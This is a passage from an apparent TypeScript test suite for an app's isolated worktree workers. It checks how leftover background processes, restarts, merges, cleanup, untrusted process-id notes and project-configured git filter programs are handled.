    expect(readFileSync(join(rig.repo, "half.txt"), "utf8")).toBe("half");
  }, testLimit(60_000));

  it("still knows a worker after a crash when a second job is given the same name", async () => {
    const rig = await makeMissions();
    const copy = await rig.start("twice", script({ "half.txt": "half" }, 60_000));
    // In the same run of the app the name is taken, and the first job can still be stopped.
    expect(() => rig.missions.start("twice", "echo", { missionId: "twice" })).toThrow(
      /already running/,
    );
    expect(rig.missions.get("twice")?.state).toBe("running");

    const next = await rig.restarted();
    const again = async (): Promise<string | undefined> => {
      next.missions.start("twice", "echo", {
        missionId: "twice",
        isolateWorktree: true,
        mutating: true,
      });
      return (await next.missions.waitForMission("twice"))?.output;
    };
    await waitFor(async () => expect(await next.missions.workerState("twice")).toBe("running"));
    expect(await again()).toMatch(/already exists/);
    const view = (await next.panel.getSnapshot()).isolatedWorktrees?.[0];
    expect(view).toMatchObject({ missionId: "twice", running: true });
    expect(
      await next.panel.mergeIsolatedWorktree({
        missionId: "twice",
        expectedDiffDigest: view?.diffDigest ?? "",
        ownerConfirmed: true,
      }),
    ).toMatchObject({ ok: false, code: "WORKER_RUNNING" });
    expect(existsSync(join(copy, "half.txt"))).toBe(true);
    await next.missions.handleHandsOff();
    expect((await rig.missions.waitForMission("twice"))?.state).toBe("failed");
    expect(await next.missions.workerState("twice")).toBe("ended");
    // An ended job's name is free again; only its copy still stands in the way of a new one.
    expect(await next.panel.cleanupIsolatedWorktree("twice")).toMatchObject({ ok: true });
    expect(await again()).not.toMatch(/already/);
  }, testLimit(60_000));

  it.skipIf(onWindows)(
    "keeps the copy while something the worker started is still at work in it",
    async () => {
      const rig = await makeMissions();
      const { missions, panel, repo } = rig;
      const until = (file: string): string =>
        `(for i in $(seq 900); do [ -e ${file} ] && break; sleep 0.1; done; echo late > late.txt)`;
      const copy = await rig.start("server", `echo now > now.txt; ${until("go")} >/dev/null 2>&1 & touch up`);
      expect((await missions.waitForMission("server"))?.state).toBe("succeeded");
      // One whose leftover works elsewhere, and one that leaves nothing behind.
      const away = await rig.start("away", `cd /; (sleep 60 >/dev/null 2>&1 &); cd "$OLDPWD"; touch a.txt up`);
      const plain = await rig.start("plain", "touch b.txt up");
      await missions.waitForMission("away");
      await missions.waitForMission("plain");

      const note = JSON.parse(readFileSync(`${copy}.worker.json`, "utf8")) as { pid: number };
      try {
        // The next run of the app sees the same.
        for (const app of [rig, await rig.restarted()]) {
          const views = (await app.panel.getSnapshot()).isolatedWorktrees ?? [];
          const seen = Object.fromEntries(views.map((v) => [v.missionId, v.backgroundRunning]));
          expect(seen).toEqual({ server: true, away: undefined, plain: undefined });
          expect(views.map((v) => v.running)).toEqual([false, false, false]);
        }
        const merge = async (id: string): Promise<{ code: string; message: string }> => {
          const views = (await panel.getSnapshot()).isolatedWorktrees ?? [];
          return panel.mergeIsolatedWorktree({
            missionId: id,
            expectedDiffDigest: views.find((v) => v.missionId === id)?.diffDigest ?? "",
            ownerConfirmed: true,
          });
        };
        for (const [id, folder] of [["away", away], ["plain", plain]] as const) {
          expect(await merge(id)).toMatchObject({ code: "MERGED" });
          expect(existsSync(folder), id).toBe(false);
        }
        const kept = await merge("server");
        expect(kept).toMatchObject({ code: "MERGED" });
        expect(kept.message).toMatch(/still running in its copy, so the copy is kept/);
        expect(existsSync(join(repo, "now.txt"))).toBe(true);
        expect((await panel.getSnapshot()).isolatedWorktrees?.[0]?.hasChanges).toBe(false);

        writeFileSync(join(copy, "go"), "");
        await waitFor(async () => {
          const view = (await panel.getSnapshot()).isolatedWorktrees?.[0];
          expect(view?.changedFiles).toEqual(["go", "late.txt"]);
          expect(view?.backgroundRunning).toBeUndefined();
        });
        expect(await merge("server")).toMatchObject({ code: "MERGED" });
        expect(readFileSync(join(repo, "late.txt"), "utf8")).toBe("late\n");
        expect(existsSync(copy)).toBe(false);
        expect(existsSync(`${copy}.worker.json`)).toBe(false);
      } finally {
        try {
          process.kill(-note.pid, "SIGKILL");
        } catch {
          // It has ended by itself.
        }
      }
    },
    testLimit(60_000),
  );

  it.skipIf(onWindows)("Hands off and a discard stop what a worker left running", async () => {
    const rig = await makeMissions();
    const { missions, panel } = rig;
    const stay = "sleep 60 >/dev/null 2>&1 & touch up";
    const kept = await rig.start("kept", `echo a > a.txt; ${stay}`);
    const unwanted = await rig.start("unwanted", stay);
    await missions.waitForMission("kept");
    await missions.waitForMission("unwanted");
    expect(await panel.cleanupIsolatedWorktree("unwanted")).toMatchObject({ ok: true });
    expect(existsSync(unwanted)).toBe(false);
    expect(await missions.workerState("kept")).toBe("background");
    await missions.handleHandsOff();
    expect(await missions.workerState("kept")).toBe("ended");
    expect(existsSync(join(kept, "a.txt"))).toBe(true);
  }, testLimit(30_000));

  it("closing the app stops a worker that an earlier run left behind, and keeps its copy", async () => {
    const cleanups: Array<() => Promise<void>> = [];
    try {
      const { daemon, rpc, workspaceDir } = await startWorkflowDaemon(cleanups);
      git(workspaceDir, "init", "-q", "-b", "main");
      git(workspaceDir, "config", "user.name", "Owner");
      git(workspaceDir, "config", "user.email", "owner@local");
      writeFileSync(join(workspaceDir, "app.txt"), "x\n");
      commitAll(workspaceDir, "first");
      const spawned = (await rpc("mission.isolatedWorker.spawn")(
        { title: "left", command: script({ "a.txt": "a" }), missionId: "left", useBubblewrap: false },
        RPC_CTX,
      )) as { worktree: { worktreePath: string } };
      const copy = spawned.worktree.worktreePath;
      tempDirs.push(copy);
      expect(existsSync(join(copy, "a.txt"))).toBe(true);

      // As an earlier run of the app would have left it: at work, and noted beside the copy.
      const ended = new AbortController();
      let noted: Promise<void> = Promise.resolve();
      const command = runCommand(script({ "b.txt": "b" }, 60_000), {
        cwd: copy,
        timeoutMs: 60_000,
        signal: ended.signal,
        onStarted: (pid) => {
          noted = new WorktreeWorkers().note(copy, pid);
        },
      });
      try {
        await noted;
        await waitFor(() => expect(existsSync(join(copy, "b.txt"))).toBe(true));
        await daemon.stop();
        const result = await Promise.race([
          command,
          new Promise((resolvePromise) => setTimeout(() => resolvePromise("still running"), 5_000)),
        ]);
        expect(result).toMatchObject({ timedOut: false });
        expect(readFileSync(join(copy, "b.txt"), "utf8")).toBe("b");
      } finally {
        ended.abort();
        await command;
      }
    } finally {
      for (const cleanup of cleanups.reverse()) await cleanup();
    }
  }, testLimit(60_000));

  it("takes no other program for a worker, and says so when it can't tell", async () => {
    const rig = await makeMissions();
    const copy = await rig.start("over", script({ "a.txt": "a" }));
    await rig.missions.waitForMission("over");
    const note = `${copy}.worker.json`;
    expect(existsSync(note)).toBe(false);
    const next = await rig.restarted();
    const view = async (): Promise<IsolatedWorkerWorktreeView | undefined> =>
      (await next.panel.getSnapshot()).isolatedWorktrees?.[0];

    // This very test's number, given to a worker that started at another time.
    writeFileSync(note, JSON.stringify({ pid: process.pid, started: "long ago" }));
    expect(await view()).toMatchObject({ running: false });
    expect(existsSync(note)).toBe(false);
    // Nothing that is not a process number is asked about, let alone stopped.
    for (const pid of [0, 1, -process.pid, 1.5, "7", null]) {
      writeFileSync(note, JSON.stringify({ pid, started: null }));
      const shown = await view();
      expect(shown?.running, String(pid)).toBe(false);
      expect(shown?.workerUnknown, String(pid)).toBeUndefined();
    }
    writeFileSync(note, JSON.stringify({ pid: process.pid, started: null }));
    const unknown = await view();
    expect(unknown).toMatchObject({ running: false, workerUnknown: true });
    expect(
      await next.panel.mergeIsolatedWorktree({
        missionId: "over",
        expectedDiffDigest: unknown?.diffDigest ?? "",
        ownerConfirmed: true,
      }),
    ).toMatchObject({ ok: true });
    expect(existsSync(note)).toBe(false);
  }, testLimit(30_000));

  it("asks about the programs of the project also when it can't get a look at the copy", async () => {
    const { repo, missions, panel, start } = await makeMissions();
    await start("asked", script({ "a.txt": "a" }));
    await missions.waitForMission("asked");
    git(repo, "config", "filter.x.clean", "cat");
    missions.inspectWorktreeDiff = () => Promise.reject(new Error("the clean filter failed"));
    expect((await panel.getSnapshot()).isolatedWorktrees).toMatchObject([
      {
        missionId: "asked",
        problem: "the clean filter failed",
        laterPrograms: [{ name: "filter.x.clean", value: "cat" }],
      },
    ]);
  }, testLimit(30_000));

  it("lists a copy it cannot read as such, instead of as one without changes", async () => {
    const { missions, panel, start } = await makeMissions();
    const copy = await start("broken", script({ "a.txt": "a" }));
    await missions.waitForMission("broken");
    rewriteDotGit(join(copy, ".git"), "gitdir: /nowhere\n");
    const view = (await panel.getSnapshot()).isolatedWorktrees?.[0];
    expect(view).toMatchObject({ missionId: "broken", diffDigest: "", laterPrograms: [] });
    expect(view?.problem).toMatch(/git/);
    expect(existsSync(join(copy, "a.txt"))).toBe(true);

    // One that is discarded while it is being looked at is not a broken copy: it is gone.
    const inspect = missions.inspectWorktreeDiff.bind(missions);
    missions.inspectWorktreeDiff = async (id) => {
      await missions.cleanupWorktree(id);
      return inspect(id);
    };
    expect((await panel.getSnapshot()).isolatedWorktrees).toEqual([]);
  }, testLimit(30_000));
});
